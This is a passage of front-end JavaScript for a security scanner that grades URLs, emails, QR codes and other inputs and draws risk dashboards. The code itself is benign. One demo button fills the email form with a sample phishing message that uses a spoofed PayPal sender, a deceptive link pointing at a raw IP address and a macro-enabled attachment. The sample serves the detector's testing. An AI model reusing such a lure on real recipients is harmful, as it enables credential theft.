(() => {
  // ---------------------------------------------------------------------------
  // Theme Switcher (Dark & Coffee) + Theme-Aware Colors
  // ---------------------------------------------------------------------------
  const THEME_STORAGE_KEY = "veil_theme_v1";
  const themeButtons = document.querySelectorAll(".theme-btn");

  let lastUrlScan = null;
  let lastEmailScan = null;
  let lastQrScan = null;
  let lastPdfScan = null;
  let lastTextScan = null;

  function getThemeToken(name, fallback) {
    const val = getComputedStyle(document.documentElement).getPropertyValue(name).trim();
    return val || fallback;
  }

  function applyTheme(themeName) {
    const chosen = themeName === "coffee" ? "coffee" : "dark";
    document.documentElement.setAttribute("data-theme", chosen);
    localStorage.setItem(THEME_STORAGE_KEY, chosen);
    themeButtons.forEach((btn) => btn.classList.toggle("active", btn.dataset.themeChoice === chosen));

    // Redraw any visible pie charts so surface/palette tokens stay crisp
    if (lastUrlScan) drawRiskPieChart("url-risk-chart", "url-chart-legend", "chart-total-label", lastUrlScan.risk);
    if (lastEmailScan) drawRiskPieChart("email-risk-chart", "email-chart-legend", "email-chart-total", lastEmailScan.risk);
    if (lastQrScan) drawRiskPieChart("qr-risk-chart", "qr-chart-legend", "qr-chart-total", lastQrScan.risk);
    if (lastPdfScan) drawRiskPieChart("pdf-risk-chart", "pdf-chart-legend", "pdf-chart-total", lastPdfScan.risk);
    if (lastTextScan) drawRiskPieChart("text-risk-chart", "text-chart-legend", "text-chart-total", lastTextScan.risk);
  }

  themeButtons.forEach((btn) => {
    btn.addEventListener("click", () => applyTheme(btn.dataset.themeChoice));
  });

  // ---------------------------------------------------------------------------
  // Navigation / Left Sidebar Switching
  // ---------------------------------------------------------------------------
  const navTabs = document.querySelectorAll(".nav-tab");
  const viewPanels = document.querySelectorAll(".view-panel");

  let awarenessLoaded = false;
  let newsLoaded = false;
  let welfareLoaded = false;

  function switchView(viewId) {
    navTabs.forEach((tab) => tab.classList.toggle("active", tab.dataset.view === viewId));
    viewPanels.forEach((panel) => {
      panel.hidden = panel.id !== viewId;
    });
    if (viewId !== "qr-view") stopQrCamera();
  }

  navTabs.forEach((tab) => {
    tab.addEventListener("click", () => {
      const targetView = tab.dataset.view;
      switchView(targetView);
      if (targetView === "history-view") loadHistory();
      if (targetView === "awareness-view" && !awarenessLoaded) loadAwareness();
      if (targetView === "news-view" && !newsLoaded) loadNews(false);
      if (targetView === "welfare-view" && !welfareLoaded) loadWelfare();
    });
  });

  // ---------------------------------------------------------------------------
  // Soothing Theme-Aware Pie / Donut Chart Renderer
  // ---------------------------------------------------------------------------
  function getChartPalette() {
    return [
      { key: "passed", label: "Passed Checks", color: getThemeToken("--ok", "#6ee7b7") },
      { key: "critical", label: "Critical", color: getThemeToken("--critical", "#fda4af") },
      { key: "high", label: "High", color: getThemeToken("--high", "#fdba74") },
      { key: "medium", label: "Medium", color: getThemeToken("--medium", "#fde68a") },
      { key: "low", label: "Low", color: getThemeToken("--low", "#93c5fd") },
      { key: "info", label: "Info", color: getThemeToken("--info", "#c4b5fd") },
    ];
  }

  function drawRiskPieChart(canvasId, legendId, totalLabelId, risk) {
    const canvas = document.getElementById(canvasId);
    const legend = document.getElementById(legendId);
    const totalLabel = document.getElementById(totalLabelId);
    if (!canvas || !legend || !risk) return;

    const palette = getChartPalette();
    const surfaceColor = getThemeToken("--surface", "#151f32");
    const borderColor = getThemeToken("--border", "#253450");
    const headingColor = getThemeToken("--heading", "#f8fafc");
    const mutedColor = getThemeToken("--muted", "#93a4bd");

    const ctx = canvas.getContext("2d");
    const dpr = window.devicePixelRatio || 1;
    const size = 210;
    canvas.width = size * dpr;
    canvas.height = size * dpr;
    canvas.style.width = `${size}px`;
    canvas.style.height = `${size}px`;
    ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    ctx.clearRect(0, 0, size, size);

    const counts = risk.severity_counts || {};
    const segments = palette.map((item) => {
      const val = item.key === "passed" ? (risk.passed_checks || 0) : (counts[item.key] || 0);
      return { ...item, value: val };
    }).filter((s) => s.value > 0);

    const total = segments.reduce((acc, s) => acc + s.value, 0);
    totalLabel.textContent = `${total} signal(s)`;

    const cx = size / 2;
    const cy = size / 2;
    const radius = 84;
    const innerRadius = 50;

    if (total === 0) {
      ctx.beginPath();
      ctx.arc(cx, cy, radius, 0, Math.PI * 2);
      ctx.fillStyle = borderColor;
      ctx.fill();
    } else {
      let startAngle = -Math.PI / 2;
      segments.forEach((seg) => {
        const sliceAngle = (seg.value / total) * Math.PI * 2;
        ctx.beginPath();
        ctx.moveTo(cx, cy);
        ctx.arc(cx, cy, radius, startAngle, startAngle + sliceAngle);
        ctx.closePath();
        ctx.fillStyle = seg.color;
        ctx.fill();
        ctx.lineWidth = 2.5;
        ctx.strokeStyle = surfaceColor;
        ctx.stroke();
        startAngle += sliceAngle;
      });
    }

    ctx.beginPath();
    ctx.arc(cx, cy, innerRadius, 0, Math.PI * 2);
    ctx.fillStyle = surfaceColor;
    ctx.fill();

    ctx.fillStyle = headingColor;
    ctx.font = "800 22px system-ui, sans-serif";
    ctx.textAlign = "center";
    ctx.textBaseline = "middle";
    ctx.fillText(`${risk.trust_score}`, cx, cy - 6);
    ctx.fillStyle = mutedColor;
    ctx.font = "600 11px system-ui, sans-serif";
    ctx.fillText(`GRADE ${risk.grade}`, cx, cy + 14);

    legend.innerHTML = "";
    palette.forEach((item) => {
      const val = item.key === "passed" ? (risk.passed_checks || 0) : (counts[item.key] || 0);
      const pct = total > 0 ? Math.round((val / total) * 100) : 0;
      const row = document.createElement("div");
      row.className = "legend-item";

      const left = document.createElement("span");
      left.className = "legend-left";
      const swatch = document.createElement("span");
      swatch.className = "legend-swatch";
      swatch.style.background = item.color;
      const text = document.createElement("span");
      text.textContent = item.label;
      left.append(swatch, text);

      const right = document.createElement("strong");
      right.textContent = `${val} (${pct}%)`;
      row.append(left, right);
      legend.appendChild(row);
    });
  }

  function renderVerdictBanner(elementId, risk, contextType) {
    const el = document.getElementById(elementId);
    if (!el) return;
    el.className = "verdict-banner";
    let msg = "";
    if (risk.trust_score >= 85) {
      if (contextType === "url") msg = "Summary: Strong security posture. Transport encryption and core browser protections are well configured.";
      else if (contextType === "qr") msg = "Summary: Safe QR payload. No quishing or dangerous scheme patterns detected.";
      else if (contextType === "pdf") msg = "Summary: Clean PDF structure. No embedded scripts, launch actions, or suspicious links found.";
      else if (contextType === "text") msg = "Summary: Low risk text. No scam lures, malicious commands, or risky links detected.";
      else msg = "Summary: Low phishing risk. No major spoofing or social-engineering red flags were detected.";
    } else if (risk.trust_score >= 60) {
      el.classList.add("warn");
      if (contextType === "url") msg = "Summary: Moderate posture. The site uses encryption, but some security headers or cookie protections are missing.";
      else if (contextType === "qr") msg = "Summary: Caution advised. Inspect the decoded destination carefully before opening or connecting.";
      else if (contextType === "pdf") msg = "Summary: Caution advised. This PDF contains active triggers, attachments, or unverified links.";
      else if (contextType === "text") msg = "Summary: Caution advised. Some suspicious phrasing or unverified links were detected.";
      else msg = "Summary: Caution advised. Some suspicious cues or missing authentication signals were detected.";
    } else {
      el.classList.add("danger");
      if (contextType === "url") msg = "Summary: Elevated risk. Important transport, header, or page security protections are missing—avoid entering sensitive credentials.";
      else if (contextType === "qr") msg = "Summary: High QR / Quishing risk! Do not open this destination or authorize payments.";
      else if (contextType === "pdf") msg = "Summary: High PDF threat risk! Embedded scripts, auto-actions, or deceptive links detected—do not open untrusted files.";
      else if (contextType === "text") msg = "Summary: High scam, malware, or secret-exposure risk! Do not click links, share OTPs, or execute commands.";
      else msg = "Summary: High phishing or spoofing risk! Do not click links, open attachments, or reply with sensitive information.";
    }
    el.textContent = msg;
  }

  function renderFindingsList(containerId, countsId, risk) {
    const countsContainer = document.getElementById(countsId);
    const list = document.getElementById(containerId);
    let activeFilter = "all";

    function drawCards() {
      list.innerHTML = "";
      const visible = activeFilter === "all"
        ? risk.findings
        : risk.findings.filter((f) => f.severity === activeFilter);

      if (!visible.length) {
        const empty = document.createElement("p");
        empty.className = "muted";
        empty.textContent = activeFilter === "all"
          ? "No security issues flagged by the current ruleset."
          : `No ${activeFilter} severity findings.`;
        list.appendChild(empty);
        return;
      }

      visible.forEach((item) => {
        const card = document.createElement("article");
        card.className = `finding-item sev-${item.severity}`;

        const head = document.createElement("div");
        head.className = "finding-head";
        const title = document.createElement("strong");
        title.textContent = `[${item.category}] ${item.title}`;
        const badge = document.createElement("span");
        badge.className = `pill sev-${item.severity}`;
        badge.textContent = item.severity;
        head.append(title, badge);

        const evidence = document.createElement("p");
        evidence.className = "finding-meta";
        evidence.textContent = `Evidence: ${item.evidence}`;

        const remediation = document.createElement("p");
        remediation.className = "finding-remediation";
        remediation.textContent = `Remediation: ${item.remediation}`;

        card.append(head, evidence, remediation);
        list.appendChild(card);
      });
    }

    countsContainer.innerHTML = "";
    const allBtn = document.createElement("button");
    allBtn.type = "button";
    allBtn.className = "pill filter-pill active-filter";
    allBtn.textContent = `All: ${risk.total_findings}`;
    allBtn.addEventListener("click", () => {
      activeFilter = "all";
      countsContainer.querySelectorAll(".filter-pill").forEach((b) => b.classList.remove("active-filter"));
      allBtn.classList.add("active-filter");
      drawCards();
    });
    countsContainer.appendChild(allBtn);

    for (const [sev, count] of Object.entries(risk.severity_counts)) {
      const btn = document.createElement("button");
      btn.type = "button";
      btn.className = `pill filter-pill sev-${sev}`;
      btn.textContent = `${sev}: ${count}`;
      btn.addEventListener("click", () => {
        activeFilter = sev;
        countsContainer.querySelectorAll(".filter-pill").forEach((b) => b.classList.remove("active-filter"));
        btn.classList.add("active-filter");
        drawCards();
      });
      countsContainer.appendChild(btn);
    }

    drawCards();
  }

  function showError(box, message) {
    box.textContent = message;
    box.hidden = false;
  }

  function clearError(box) {
    box.textContent = "";
    box.hidden = true;
  }

  // ---------------------------------------------------------------------------
  // Downloadable Summary Report Exporter (Connected to /api/export-report)
  // ---------------------------------------------------------------------------
  async function downloadSummaryReport(scanType, scanData) {
    if (!scanData) return;
    try {
      const res = await fetch("/api/export-report", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ scan_type: scanType, result: scanData }),
      });
      if (!res.ok) return;
      const blob = await res.blob();
      const url = URL.createObjectURL(blob);
      const a = document.createElement("a");
      a.href = url;
      a.download = `veil-${scanType}-summary.html`;
      document.body.appendChild(a);
      a.click();
      a.remove();
      URL.revokeObjectURL(url);
    } catch {
      // Ignore transient network errors
    }
  }

  // ---------------------------------------------------------------------------
  // WINDOW 1: URL Analyzer
  // ---------------------------------------------------------------------------
  const form = document.getElementById("analyze-form");
  const urlInput = document.getElementById("url-input");
  const analyzeBtn = document.getElementById("analyze-btn");
  const errorBox = document.getElementById("form-error");
  const loadingState = document.getElementById("loading-state");
  const urlEmptyState = document.getElementById("url-empty-state");
  const dashboard = document.getElementById("dashboard");
  const urlExportActions = document.getElementById("url-export-actions");

  function validateClientUrl(raw) {
    const trimmed = raw.trim();
    if (!trimmed) return { valid: false, message: "Please enter a website URL." };
    const candidate = /^https?:\/\//i.test(trimmed) ? trimmed : `https://${trimmed}`;
    try {
      const parsed = new URL(candidate);
      if (!["http:", "https:"].includes(parsed.protocol)) {
        return { valid: false, message: "Only HTTP and HTTPS URLs are supported." };
      }
      return { valid: true, url: parsed.href };
    } catch {
      return { valid: false, message: "Please enter a valid URL (e.g., https://example.com)." };
    }
  }

  function setLoading(isLoading) {
    analyzeBtn.disabled = isLoading;
    loadingState.hidden = !isLoading;
    if (isLoading) {
      urlEmptyState.hidden = true;
      dashboard.hidden = true;
      urlExportActions.hidden = true;
    }
  }

  function renderPillarBars(container, pillarScores) {
    container.innerHTML = "";
    const labels = [
      ["transport", "Transport & TLS"],
      ["headers", "HTTP Headers"],
      ["cookies", "Cookie Hygiene"],
      ["content", "URL & Content"],
    ];
    labels.forEach(([key, label]) => {
      const score = pillarScores?.[key] ?? 100;
      const color =
        score >= 85 ? getThemeToken("--ok", "#6ee7b7")
        : score >= 65 ? getThemeToken("--low", "#93c5fd")
        : score >= 45 ? getThemeToken("--medium", "#fde68a")
        : getThemeToken("--critical", "#fda4af");

      const row = document.createElement("div");
      row.className = "pillar-row";

      const meta = document.createElement("div");
      meta.className = "pillar-meta";
      const nameSpan = document.createElement("span");
      nameSpan.textContent = label;
      const valSpan = document.createElement("strong");
      valSpan.textContent = `${score}/100`;
      meta.append(nameSpan, valSpan);

      const track = document.createElement("div");
      track.className = "bar-track";
      const fill = document.createElement("div");
      fill.className = "bar-fill";
      fill.style.width = `${score}%`;
      fill.style.background = color;
      track.appendChild(fill);

      row.append(meta, track);
      container.appendChild(row);
    });
  }

  function renderUrlDashboard(data) {
    lastUrlScan = data;
    const { target, risk, url_analysis, tls, headers, cookies, content, technologies } = data;
    urlEmptyState.hidden = true;

    renderVerdictBanner("url-verdict-banner", risk, "url");
    document.getElementById("trust-score").textContent = `${risk.trust_score}/100`;
    const gradeEl = document.getElementById("grade-badge");
    gradeEl.textContent = risk.grade;
    gradeEl.className = `grade-badge grade-${risk.grade}`;
    document.getElementById("risk-level").textContent = risk.risk_level;
    document.getElementById("passed-badge").textContent = `${risk.passed_checks || 0} passed`;

    renderPillarBars(document.getElementById("pillar-bars"), risk.pillar_scores);
    drawRiskPieChart("url-risk-chart", "url-chart-legend", "chart-total-label", risk);

    document.getElementById("final-url").textContent = target.final_url;
    document.getElementById("resolved-ip").textContent = target.resolved_ip;
    document.getElementById("status-code").textContent = String(target.status_code);
    document.getElementById("redirect-count").textContent = String(url_analysis.redirect_count);
    document.getElementById("tls-protocol").textContent = tls?.enabled ? (tls.protocol || "Enabled") : "None (HTTP)";
    document.getElementById("tls-issuer").textContent = tls?.issuer || "N/A";
    document.getElementById("tls-expiry").textContent =
      typeof tls?.expires_in_days === "number" ? `${tls.expires_in_days} days` : "N/A";

    renderFindingsList("findings-list", "severity-counts", risk);

    document.getElementById("headers-summary").textContent = `${headers.present_count} present, ${headers.missing_count} missing`;
    const headersList = document.getElementById("headers-list");
    headersList.innerHTML = "";
    Object.keys(headers.present).forEach((name) => {
      const li = document.createElement("li");
      li.innerHTML = `<span></span><span class="status-ok">Present</span>`;
      li.firstChild.textContent = name;
      headersList.appendChild(li);
    });
    headers.missing.forEach((name) => {
      const li = document.createElement("li");
      li.innerHTML = `<span></span><span class="status-miss">Missing</span>`;
      li.firstChild.textContent = name;
      headersList.appendChild(li);
    });

    document.getElementById("cookies-summary").textContent = `${cookies.total_cookies} observed`;
    const cookiesList = document.getElementById("cookies-list");
    cookiesList.innerHTML = "";
    if (!cookies.cookies.length) {
      const empty = document.createElement("p");
      empty.className = "muted";
      empty.textContent = "No Set-Cookie headers observed.";
      cookiesList.appendChild(empty);
    } else {
      cookies.cookies.forEach((c) => {
        const row = document.createElement("div");
        row.className = "cookie-row";
        row.textContent = `${c.name} — Secure: ${c.secure ? "Yes" : "No"}, HttpOnly: ${c.httponly ? "Yes" : "No"}, SameSite: ${c.samesite}`;
        cookiesList.appendChild(row);
      });
    }

    document.getElementById("content-summary").textContent = content
      ? `Forms: ${content.forms_count}, External scripts: ${content.external_scripts} (${content.sri_protected_scripts} SRI), Mixed content: ${content.mixed_content_count}`
      : "";
    const techList = document.getElementById("tech-list");
    techList.innerHTML = "";
    if (!technologies.length) {
      const li = document.createElement("li");
      li.className = "muted";
      li.textContent = "No distinct signatures detected.";
      techList.appendChild(li);
    } else {
      technologies.forEach((t) => {
        const li = document.createElement("li");
        li.className = "chip";
        li.textContent = `${t.name} (${t.source})`;
        techList.appendChild(li);
      });
    }

    dashboard.hidden = false;
    urlExportActions.hidden = false;
  }

  async function runUrlAnalysis(rawUrl) {
    clearError(errorBox);
    const check = validateClientUrl(rawUrl);
    if (!check.valid) {
      showError(errorBox, check.message);
      return;
    }
    urlInput.value = check.url;
    setLoading(true);
    try {
      const response = await fetch("/api/analyze", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ url: check.url }),
      });
      const data = await response.json().catch(() => ({}));
      if (!response.ok) {
        showError(errorBox, data.error || "Analysis failed. Please verify the URL and try again.");
        return;
      }
      renderUrlDashboard(data);
      saveClientHistoryFallback({
        id: data.history_id || String(Date.now()),
        scan_type: "url",
        label: data.target.final_url,
        trust_score: data.risk.trust_score,
        grade: data.risk.grade,
        risk_level: data.risk.risk_level,
        total_findings: data.risk.total_findings,
        scanned_at: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
        result: data,
      });
      refreshHistoryCount();
    } catch {
      showError(errorBox, "Network error communicating with the VEIL backend.");
    } finally {
      setLoading(false);
    }
  }

  form.addEventListener("submit", (event) => {
    event.preventDefault();
    runUrlAnalysis(urlInput.value);
  });

  document.querySelectorAll(".sample-chip[data-url]").forEach((chip) => {
    chip.addEventListener("click", () => {
      switchView("url-view");
      runUrlAnalysis(chip.dataset.url);
    });
  });

  document.getElementById("download-url-report").addEventListener("click", () => downloadSummaryReport("url", lastUrlScan));
  document.getElementById("print-url-report").addEventListener("click", () => window.print());

  // ---------------------------------------------------------------------------
  // WINDOW 2: Email Analyzer
  // ---------------------------------------------------------------------------
  const emailForm = document.getElementById("email-form");
  const emailSender = document.getElementById("email-sender");
  const emailReplyTo = document.getElementById("email-reply-to");
  const emailSubject = document.getElementById("email-subject");
  const emailHeaders = document.getElementById("email-headers");
  const emailBody = document.getElementById("email-body");
  const emailAnalyzeBtn = document.getElementById("email-analyze-btn");
  const emailError = document.getElementById("email-error");
  const emailDashboard = document.getElementById("email-dashboard");
  const emailExportActions = document.getElementById("email-export-actions");

  function renderEmailDashboard(data) {
    lastEmailScan = data;
    const { risk, auth_checks, extracted_urls } = data;
    renderVerdictBanner("email-verdict-banner", risk, "email");
    document.getElementById("email-trust-score").textContent = `${risk.trust_score}/100`;
    const gradeEl = document.getElementById("email-grade-badge");
    gradeEl.textContent = risk.grade;
    gradeEl.className = `grade-badge grade-${risk.grade}`;
    document.getElementById("email-risk-level").textContent = risk.risk_level;

    const authBox = document.getElementById("email-auth-badges");
    authBox.innerHTML = "";
    Object.entries(auth_checks || {}).forEach(([proto, status]) => {
      const span = document.createElement("span");
      const cls = status === "PASS" ? "sev-low" : status.includes("FAIL") ? "sev-critical" : "sev-info";
      span.className = `pill ${cls}`;
      span.textContent = `${proto.toUpperCase()}: ${status}`;
      authBox.appendChild(span);
    });

    drawRiskPieChart("email-risk-chart", "email-chart-legend", "email-chart-total", risk);

    document.getElementById("email-links-count").textContent = String(extracted_urls.length);
    const linksBox = document.getElementById("email-links-list");
    linksBox.innerHTML = "";
    if (!extracted_urls.length) {
      const p = document.createElement("p");
      p.className = "muted";
      p.textContent = "No embedded HTTP/HTTPS links detected.";
      linksBox.appendChild(p);
    } else {
      extracted_urls.forEach((link) => {
        const row = document.createElement("div");
        row.className = "link-row";
        const span = document.createElement("span");
        span.textContent = link;
        span.title = link;
        const btn = document.createElement("button");
        btn.type = "button";
        btn.className = "btn-secondary";
        btn.textContent = "Scan URL";
        btn.addEventListener("click", () => {
          switchView("url-view");
          runUrlAnalysis(link);
        });
        row.append(span, btn);
        linksBox.appendChild(row);
      });
    }

    renderFindingsList("email-findings-list", "email-severity-counts", risk);
    emailDashboard.hidden = false;
    emailExportActions.hidden = false;
  }

  emailForm.addEventListener("submit", async (event) => {
    event.preventDefault();
    clearError(emailError);
    emailAnalyzeBtn.disabled = true;
    try {
      const response = await fetch("/api/analyze-email", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sender: emailSender.value,
          reply_to: emailReplyTo.value,
          subject: emailSubject.value,
          headers: emailHeaders.value,
          body: emailBody.value,
        }),
      });
      const data = await response.json().catch(() => ({}));
      if (!response.ok) {
        showError(emailError, data.error || "Email analysis failed.");
        return;
      }
      renderEmailDashboard(data);
      saveClientHistoryFallback({
        id: data.history_id || String(Date.now()),
        scan_type: "email",
        label: `${data.sender} — ${data.subject}`.slice(0, 90),
        trust_score: data.risk.trust_score,
        grade: data.risk.grade,
        risk_level: data.risk.risk_level,
        total_findings: data.risk.total_findings,
        scanned_at: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
        result: data,
      });
      refreshHistoryCount();
    } catch {
      showError(emailError, "Network error communicating with the VEIL backend.");
    } finally {
      emailAnalyzeBtn.disabled = false;
    }
  });

  document.getElementById("email-sample-phish").addEventListener("click", () => {
    emailSender.value = "PayPal Security <support@paypa1-verify.xyz>";
    emailReplyTo.value = "urgent-desk@billing-update.top";
    emailSubject.value = "URGENT: Your account has been suspended - Verify within 24 hours";
    emailHeaders.value = "Authentication-Results: mx.example.net; spf=fail; dkim=fail; dmarc=fail";
    emailBody.value =
      'Dear Customer,\nUnauthorized login detected. Confirm your password immediately or your account will be locked.\n' +
      '<a href="http://198.51.100.42/login">https://paypal.com/verify</a>\n' +
      'Also review the attached invoice_details.docm or click https://bit.ly/3fakeLink.';
  });

  document.getElementById("email-sample-safe").addEventListener("click", () => {
    emailSender.value = "GitHub <noreply@github.com>";
    emailReplyTo.value = "noreply@github.com";
    emailSubject.value = "Weekly digest for your repositories";
    emailHeaders.value = "Authentication-Results: mx.example.net; spf=pass; dkim=pass; dmarc=pass";
    emailBody.value = "Here is your weekly repository summary: https://github.com/notifications";
  });

  document.getElementById("email-clear-btn").addEventListener("click", () => {
    emailForm.reset();
    clearError(emailError);
    emailDashboard.hidden = true;
    emailExportActions.hidden = true;
  });

  document.getElementById("download-email-report").addEventListener("click", () => downloadSummaryReport("email", lastEmailScan));
  document.getElementById("print-email-report").addEventListener("click", () => window.print());

  // ---------------------------------------------------------------------------
  // WINDOW 3: QR Code Scanner
  // ---------------------------------------------------------------------------
  const qrDropzone = document.getElementById("qr-dropzone");
  const qrFileInput = document.getElementById("qr-file-input");
  const qrPreviewImg = document.getElementById("qr-preview-img");
  const qrVideo = document.getElementById("qr-video");
  const qrPlaceholder = document.getElementById("qr-preview-placeholder");
  const qrStopCamBtn = document.getElementById("qr-stop-cam-btn");
  const qrError = document.getElementById("qr-error");
  const qrLoading = document.getElementById("qr-loading");
  const qrDashboard = document.getElementById("qr-dashboard");
  const qrExportActions = document.getElementById("qr-export-actions");

  let qrStream = null;
  let qrCamTimer = null;

  function stopQrCamera() {
    if (qrCamTimer) {
      clearInterval(qrCamTimer);
      qrCamTimer = null;
    }
    if (qrStream) {
      qrStream.getTracks().forEach((t) => t.stop());
      qrStream = null;
    }
    qrVideo.srcObject = null;
    qrVideo.hidden = true;
    qrStopCamBtn.hidden = true;
  }

  function renderQrDashboard(data) {
    lastQrScan = data;
    const { risk, raw_payload, payload_type, url_scan, url_scan_error } = data;
    renderVerdictBanner("qr-verdict-banner", risk, "qr");

    document.getElementById("qr-trust-score").textContent = `${risk.trust_score}/100`;
    const gradeEl = document.getElementById("qr-grade-badge");
    gradeEl.textContent = risk.grade;
    gradeEl.className = `grade-badge grade-${risk.grade}`;
    document.getElementById("qr-risk-level").textContent = risk.risk_level;
    document.getElementById("qr-payload-type").textContent = payload_type;
    document.getElementById("qr-raw-payload").textContent = raw_payload;

    drawRiskPieChart("qr-risk-chart", "qr-chart-legend", "qr-chart-total", risk);
    renderFindingsList("qr-findings-list", "qr-severity-counts", risk);

    const urlBox = document.getElementById("qr-url-scan-summary");
    urlBox.innerHTML = "";
    if (url_scan) {
      const p = document.createElement("p");
      p.style.marginBottom = "0.65rem";
      p.textContent = `Destination ${url_scan.target.final_url} scored ${url_scan.risk.trust_score}/100 (Grade ${url_scan.risk.grade}) — ${url_scan.risk.risk_level}.`;
      const btn = document.createElement("button");
      btn.type = "button";
      btn.className = "btn-secondary";
      btn.textContent = "Open Full Website Report";
      btn.addEventListener("click", () => {
        switchView("url-view");
        urlInput.value = url_scan.target.final_url;
        renderUrlDashboard(url_scan);
      });
      urlBox.append(p, btn);
    } else if (url_scan_error) {
      const p = document.createElement("p");
      p.textContent = `Linked URL check blocked or unreachable: ${url_scan_error}`;
      urlBox.appendChild(p);
    } else {
      const p = document.createElement("p");
      p.textContent = "This QR code does not contain an HTTP/HTTPS URL.";
      urlBox.appendChild(p);
    }

    qrDashboard.hidden = false;
    qrExportActions.hidden = false;
  }

  async function submitQrRequest(fetchOptions) {
    clearError(qrError);
    qrLoading.hidden = false;
    qrDashboard.hidden = true;
    qrExportActions.hidden = true;
    try {
      const res = await fetch("/api/scan-qr", fetchOptions);
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        showError(qrError, data.error || "Failed to decode QR code.");
        return;
      }
      renderQrDashboard(data);
      saveClientHistoryFallback({
        id: data.history_id || String(Date.now()),
        scan_type: "qr",
        label: data.raw_payload.slice(0, 90),
        trust_score: data.risk.trust_score,
        grade: data.risk.grade,
        risk_level: data.risk.risk_level,
        total_findings: data.risk.total_findings,
        scanned_at: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
        result: data,
      });
      refreshHistoryCount();
    } catch {
      showError(qrError, "Network error communicating with the VEIL backend.");
    } finally {
      qrLoading.hidden = true;
    }
  }

  function scanQrImageFile(file) {
    if (!file) return;
    stopQrCamera();
    qrPlaceholder.hidden = true;
    qrPreviewImg.src = URL.createObjectURL(file);
    qrPreviewImg.hidden = false;

    const formData = new FormData();
    formData.append("file", file);
    submitQrRequest({ method: "POST", body: formData });
  }

  document.getElementById("qr-choose-btn").addEventListener("click", () => qrFileInput.click());
  qrFileInput.addEventListener("change", () => {
    if (qrFileInput.files?.[0]) scanQrImageFile(qrFileInput.files[0]);
  });

  qrDropzone.addEventListener("dragover", (e) => {
    e.preventDefault();
    qrDropzone.classList.add("dragover");
  });
  qrDropzone.addEventListener("dragleave", () => qrDropzone.classList.remove("dragover"));
  qrDropzone.addEventListener("drop", (e) => {
    e.preventDefault();
    qrDropzone.classList.remove("dragover");
    if (e.dataTransfer?.files?.[0]) scanQrImageFile(e.dataTransfer.files[0]);
  });

  document.addEventListener("paste", (e) => {
    const qrPanel = document.getElementById("qr-view");
    if (qrPanel.hidden) return;
    const items = e.clipboardData?.items || [];
    for (const item of items) {
      if (item.type.startsWith("image/")) {
        const file = item.getAsFile();
        if (file) scanQrImageFile(file);
        break;
      }
    }
  });

  document.querySelectorAll(".qr-sample-btn").forEach((btn) => {
    btn.addEventListener("click", () => {
      stopQrCamera();
      const sample = btn.dataset.sample;
      qrPlaceholder.hidden = true;
      qrPreviewImg.src = `/api/qr-sample?kind=${encodeURIComponent(sample)}&t=${Date.now()}`;
      qrPreviewImg.hidden = false;
      submitQrRequest({
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ sample }),
      });
    });
  });

  document.getElementById("qr-camera-btn").addEventListener("click", async () => {
    clearError(qrError);
    if (!navigator.mediaDevices?.getUserMedia) {
      showError(qrError, "Camera access is not supported in this browser. Upload or drop a QR image instead.");
      return;
    }
    try {
      stopQrCamera();
      qrStream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "environment" } });
      qrPreviewImg.hidden = true;
      qrPlaceholder.hidden = true;
      qrVideo.srcObject = qrStream;
      qrVideo.hidden = false;
      qrStopCamBtn.hidden = false;

      const snapCanvas = document.createElement("canvas");
      const detector = "BarcodeDetector" in window ? new window.BarcodeDetector({ formats: ["qr_code"] }) : null;

      qrCamTimer = setInterval(async () => {
        if (!qrVideo.videoWidth) return;
        if (detector) {
          try {
            const codes = await detector.detect(qrVideo);
            if (codes.length && codes[0].rawValue) {
              stopQrCamera();
              submitQrRequest({
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ payload: codes[0].rawValue }),
              });
            }
          } catch {
            // Continue scanning
          }
        } else {
          snapCanvas.width = qrVideo.videoWidth;
          snapCanvas.height = qrVideo.videoHeight;
          snapCanvas.getContext("2d").drawImage(qrVideo, 0, 0);
          snapCanvas.toBlob(async (blob) => {
            if (!blob || !qrStream) return;
            const fd = new FormData();
            fd.append("file", blob, "frame.png");
            const res = await fetch("/api/scan-qr", { method: "POST", body: fd }).catch(() => null);
            if (res?.ok) {
              const data = await res.json();
              stopQrCamera();
              renderQrDashboard(data);
              refreshHistoryCount();
            }
          }, "image/png");
        }
      }, 900);
    } catch {
      showError(qrError, "Could not access camera. Check browser permissions or upload a QR image.");
    }
  });

  qrStopCamBtn.addEventListener("click", () => {
    stopQrCamera();
    qrPlaceholder.hidden = false;
  });

  document.getElementById("download-qr-report").addEventListener("click", () => downloadSummaryReport("qr", lastQrScan));
  document.getElementById("print-qr-report").addEventListener("click", () => window.print());

  // ---------------------------------------------------------------------------
  // Shared Helper for Extracted Links + Linked URL Summary (PDF & Text)
  // ---------------------------------------------------------------------------
  function renderExtractedLinksWithScan(countId, listId, summaryId, urls, urlScan, urlScanError) {
    document.getElementById(countId).textContent = String((urls || []).length);
    const linksBox = document.getElementById(listId);
    linksBox.innerHTML = "";
    if (!urls || !urls.length) {
      const p = document.createElement("p");
      p.className = "muted";
      p.textContent = "No embedded HTTP/HTTPS links detected.";
      linksBox.appendChild(p);
    } else {
      urls.forEach((link) => {
        const row = document.createElement("div");
        row.className = "link-row";
        const span = document.createElement("span");
        span.textContent = link;
        span.title = link;
        const btn = document.createElement("button");
        btn.type = "button";
        btn.className = "btn-secondary";
        btn.textContent = "Scan URL";
        btn.addEventListener("click", () => {
          switchView("url-view");
          runUrlAnalysis(link);
        });
        row.append(span, btn);
        linksBox.appendChild(row);
      });
    }

    const sumBox = document.getElementById(summaryId);
    sumBox.innerHTML = "";
    if (urlScan) {
      const p = document.createElement("p");
      p.style.marginBottom = "0.45rem";
      p.textContent = `Primary link (${urlScan.target.final_url}) scored ${urlScan.risk.trust_score}/100 (Grade ${urlScan.risk.grade}).`;
      const btn = document.createElement("button");
      btn.type = "button";
      btn.className = "btn-secondary";
      btn.textContent = "Open Full Website Report";
      btn.addEventListener("click", () => {
        switchView("url-view");
        urlInput.value = urlScan.target.final_url;
